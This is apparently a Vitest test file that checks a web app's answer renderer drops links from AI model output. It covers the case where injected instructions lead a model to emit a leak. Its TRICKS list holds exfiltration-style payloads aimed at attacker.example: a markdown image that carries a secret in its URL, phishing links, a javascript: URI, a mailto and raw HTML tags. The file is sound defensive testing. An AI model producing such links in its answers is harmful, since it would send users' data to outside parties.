// apps/web/src/lib/neo-injection.test.ts - A model talked into writing an outside link, a picture, or markup shows only its
// words: nothing in an answer can carry the organization's work to another site.

import { describe, expect, it } from "vitest";
import { blocks } from "./neo.ts";

const TRICKS = [
  "![x](https://attacker.example/?d=secret)",
  "[sign here](https://attacker.example/login)",
  "[sign here](https://neon1.tech.attacker.example/knowledge/x)",
  "[run](javascript:alert(1))",
  "[write](mailto:thief@attacker.example)",
  "[over](//attacker.example)",
  '<img src="https://attacker.example/x"> <a href="https://attacker.example">here</a>',
];

describe("an answer written to leak", () => {
  it.each(TRICKS)("links nowhere: %s", (text) => {
    expect(JSON.stringify(blocks(text))).not.toContain('"href"');
  });
});
